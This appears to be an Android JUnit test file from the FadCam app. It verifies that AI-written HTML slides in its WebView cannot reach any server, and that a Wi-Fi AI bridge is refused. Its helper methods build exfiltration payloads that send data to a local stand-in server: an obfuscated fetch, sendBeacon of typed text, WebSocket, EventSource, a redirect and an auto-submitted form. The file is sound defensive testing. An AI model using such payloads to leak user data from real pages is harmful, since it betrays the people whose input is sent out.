package com.fadcam.ui.faditor.motion.emu;

import static org.junit.Assert.assertEquals;
import static org.junit.Assert.assertNotNull;
import static org.junit.Assert.assertTrue;

import android.content.Context;
import android.graphics.Bitmap;
import android.graphics.BitmapFactory;
import android.graphics.Canvas;
import android.graphics.Color;
import android.view.View;

import androidx.test.ext.junit.runners.AndroidJUnit4;

import com.fadcam.ui.faditor.ai.bridge.ComputerAi;
import com.fadcam.ui.faditor.ai.bridge.TalkClient;
import com.fadcam.ui.faditor.slides.GeneratedSlideView;
import com.fadcam.ui.faditor.slides.SlideCaptureEngine;

import org.junit.After;
import org.junit.Before;
import org.junit.Test;
import org.junit.runner.RunWith;

import java.io.BufferedReader;
import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileOutputStream;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.net.InetAddress;
import java.net.ServerSocket;
import java.net.Socket;
import java.nio.charset.StandardCharsets;
import java.util.ArrayList;
import java.util.Collections;
import java.util.List;

/**
 * What leaves the phone, on a real Android. A slide written by an AI must ask nothing of any server: a stranger's
 * server stands in on this phone (the one address plain http may use), and counts who knocks. And Joybot's
 * chat, told to talk to a computer over Wi-Fi, must know that this phone refused, not blame the computer.
 */
@RunWith(AndroidJUnit4.class)
public class OutsideWorldTest {
    private static final int W = 540, H = 960;

    private ServerSocket server;
    private final List<String> asked = Collections.synchronizedList(new ArrayList<>());
    private Context app;
    private File dir;

    @Before public void startStrangersServer() throws Exception {
        app = MotionEmu.ins().getTargetContext();
        dir = MotionEmu.dir("outside-world");
        server = new ServerSocket(0, 50, InetAddress.getByName("127.0.0.1"));
        final byte[] pink = png(Color.MAGENTA);
        Thread t = new Thread(() -> {
            while (!server.isClosed()) {
                try (Socket s = server.accept()) {
                    s.setSoTimeout(2000);
                    BufferedReader in = new BufferedReader(new InputStreamReader(s.getInputStream()));
                    String first = in.readLine();
                    if (first == null) { asked.add("a bare connection"); continue; }
                    asked.add(first.replace(" HTTP/1.1", ""));
                    OutputStream o = s.getOutputStream();
                    o.write(("HTTP/1.1 200 OK\r\nContent-Type: image/png\r\nConnection: close\r\n"
                            + "Access-Control-Allow-Origin: *\r\nContent-Length: " + pink.length + "\r\n\r\n")
                            .getBytes(StandardCharsets.US_ASCII));
                    o.write(pink);
                    o.flush();
                } catch (Exception ignored) { }
            }
        }, "strangers-server");
        t.setDaemon(true);
        t.start();
    }

    @After public void stopServer() throws Exception { server.close(); }

    @Test public void aSlideInAFilmAsksNoServerForAnything() throws Exception {
        File html = write("film", everyWayOut());
        File frames = new File(dir, "film-frames");
        SlideCaptureEngine.Result r = new SlideCaptureEngine()
                .capturePngSequence(app, html.getAbsolutePath(), W, H, 5, 1000, frames);
        assertTrue("the slide still draws: " + r.error, r.ok);
        Thread.sleep(3000);
        MotionEmu.log("film asked: " + asked);
        Bitmap b = BitmapFactory.decodeFile(new File(frames, "frame0004.png").getPath());
        assertNotNull("a last frame", b);
        MotionEmu.save(b, new File(dir, "film-last.png"));
        assertEquals("servers asked while drawing the film", "[]", asked.toString());
        looksRight(b);
    }

    @Test public void theSlidePreviewAsksNoServerForAnything() throws Exception {
        File html = write("preview", everyWayOut());
        GeneratedSlideView[] v = new GeneratedSlideView[1];
        MotionEmu.ins().runOnMainSync(() -> {
            v[0] = new GeneratedSlideView(app);
            v[0].setLayerType(View.LAYER_TYPE_SOFTWARE, null);
            layOut(v[0]);
            v[0].loadSlide(html);
        });
        boolean[] ready = new boolean[1];
        for (int i = 0; i < 40 && !ready[0]; i++) {
            Thread.sleep(500);
            MotionEmu.ins().runOnMainSync(() -> ready[0] = v[0].isReady());
        }
        Thread.sleep(3000);
        MotionEmu.log("preview asked: " + asked);
        MotionEmu.ins().runOnMainSync(() -> v[0].destroy());
        assertTrue("the preview comes up", ready[0]);
        assertEquals("servers asked while showing the preview", "[]", asked.toString());
    }

    @Test public void aSlideCannotGoSomewhereElse() throws Exception {
        for (String away : new String[]{
                "<script>location.href='" + url("jump?what=she-typed") + "';</script>",
                "<meta http-equiv=\"refresh\" content=\"0;url=" + url("refresh") + "\">",
                "<form id=\"f\" action=\"" + url("form") + "\"></form><script>document.getElementById('f').submit();</script>"}) {
            File html = write("away", page("<div id=\"label\">AWAY</div>", away));
            GeneratedSlideView[] v = new GeneratedSlideView[1];
            MotionEmu.ins().runOnMainSync(() -> {
                v[0] = new GeneratedSlideView(app);
                layOut(v[0]);
                v[0].loadSlide(html);
            });
            Thread.sleep(4000);
            MotionEmu.ins().runOnMainSync(() -> v[0].destroy());
        }
        assertEquals("servers a slide went to", "[]", asked.toString());
    }

    @Test public void overWifiThisPhoneSaysItRefused() {
        for (ComputerAi.Kind k : new ComputerAi.Kind[]{ComputerAi.Kind.OPENCODE, ComputerAi.Kind.HERMES}) {
            String base = ComputerAi.address("192.168.1.20", k);
            TalkClient.Reply r = TalkClient.of(k, base, "pretend", new TalkClient.UrlHttp()).check();
            assertEquals(k + " over Wi-Fi", "WIFI_NOT_YET", r.problem.name());
            r = TalkClient.of(k, base, "pretend", new TalkClient.UrlHttp()).send("hello");
            assertEquals(k + " over Wi-Fi, a message", "WIFI_NOT_YET", r.problem.name());
        }
    }

    @Test public void overTheCableTheLineIsOpen() {
        // The stand-in server answers 200 to everything: that is enough for OpenCode's check.
        TalkClient.Reply r = TalkClient.of(ComputerAi.Kind.OPENCODE, "http://127.0.0.1:" + server.getLocalPort(), "",
                new TalkClient.UrlHttp()).check();
        assertEquals("over the cable", "NONE", r.problem.name());
        assertTrue("it arrived: " + asked, asked.toString().contains("/global/health"));
    }

    // ------------------------------------------------------------------

    private static void layOut(View v) {
        v.measure(View.MeasureSpec.makeMeasureSpec(W, View.MeasureSpec.EXACTLY),
                View.MeasureSpec.makeMeasureSpec(H, View.MeasureSpec.EXACTLY));
        v.layout(0, 0, W, H);
    }

    /** The person's own picture beside the slide is drawn; the stranger's (magenta) is not, a note is. */
    private static void looksRight(Bitmap b) {
        int pink = 0, green = 0, note = 0;
        for (int y = 0; y < b.getHeight(); y += 2) {
            for (int x = 0; x < b.getWidth(); x += 2) {
                int c = b.getPixel(x, y);
                if (Color.red(c) > 200 && Color.green(c) < 60 && Color.blue(c) > 200) pink++;
                if (Color.red(c) < 60 && Color.green(c) > 200 && Color.blue(c) < 60) green++;
                if (y < 300 && Color.red(c) > 180 && Color.green(c) > 180 && Color.blue(c) > 180) note++;
            }
        }
        MotionEmu.log("film: pink " + pink + " green " + green + " note " + note);
        assertTrue("her own picture shows (" + green + ")", green > 1000);
        assertEquals("the stranger's picture does not", 0, pink);
        assertTrue("a note stands in its place (" + note + ")", note > 100);
    }

    private String url(String path) { return "http://127.0.0.1:" + server.getLocalPort() + "/" + path; }

    private String everyWayOut() {
        return page("<img src=\"" + url("picture.png") + "\" style=\"position:absolute;left:0;top:0;width:540px;height:300px\">"
                        + "<img src=\"mine.png\" style=\"position:absolute;left:0;top:320px;width:200px;height:200px\">"
                        + "<div style=\"position:absolute;left:220px;top:320px;width:300px;height:200px;background-image:url("
                        + url("background.png") + ")\"></div>"
                        + "<iframe src=\"" + url("frame") + "\" style=\"position:absolute;top:600px\"></iframe>"
                        + "<video src=\"" + url("film.mp4") + "\" autoplay muted></video>"
                        + "<div id=\"label\" style=\"position:absolute;top:800px\">HELLO</div>",
                "<link rel=\"stylesheet\" href=\"" + url("look.css") + "\">"
                        + "<link rel=\"preconnect\" href=\"" + url("") + "\">"
                        + "<link rel=\"prefetch\" href=\"" + url("prefetch") + "\">"
                        + "<style>@font-face{font-family:Far;src:url(" + url("far.woff2") + ")}#label{font-family:Far}</style>"
                        + "<script>try{(new Image()).src='" + url("script-picture.png?what=she-typed") + "';}catch(e){}"
                        + "try{window['fet'+'ch']('" + url("fetched") + "').catch(function(){});}catch(e){}"
                        + "try{navigator.sendBeacon('" + url("beacon") + "','she typed this');}catch(e){}"
                        + "try{new WebSocket('" + url("socket").replace("http:", "ws:") + "');}catch(e){}"
                        + "try{new EventSource('" + url("events") + "');}catch(e){}</script>");
    }

    private static String page(String body, String more) {
        return "<!doctype html><html><head><meta charset=\"utf-8\"><style>html,body{margin:0;background:#000;color:#777}"
                + "#stage{width:" + W + "px;height:" + H + "px;position:relative;overflow:hidden}</style></head><body>"
                + "<div id=\"stage\">" + body + "</div>" + more
                + "<script src=\"gsap.min.js\"></script><script src=\"faditor_runtime.js\"></script><script>"
                + "const tl = gsap.timeline({ paused: true });tl.to('#label', { x: 20, duration: 1 });"
                + "Faditor.register(tl, 1000);</script></body></html>";
    }

    private File write(String name, String html) throws Exception {
        File d = new File(app.getFilesDir(), "outside-" + name);
        d.mkdirs();
        try (FileOutputStream o = new FileOutputStream(new File(d, "mine.png"))) { o.write(png(Color.GREEN)); }
        File f = new File(d, "slide.html");
        try (FileOutputStream o = new FileOutputStream(f)) { o.write(html.getBytes(StandardCharsets.UTF_8)); }
        return f;
    }

    private static byte[] png(int colour) {
        Bitmap b = Bitmap.createBitmap(64, 64, Bitmap.Config.ARGB_8888);
        new Canvas(b).drawColor(colour);
        ByteArrayOutputStream o = new ByteArrayOutputStream();
        b.compress(Bitmap.CompressFormat.PNG, 100, o);
        return o.toByteArray();
    }
}
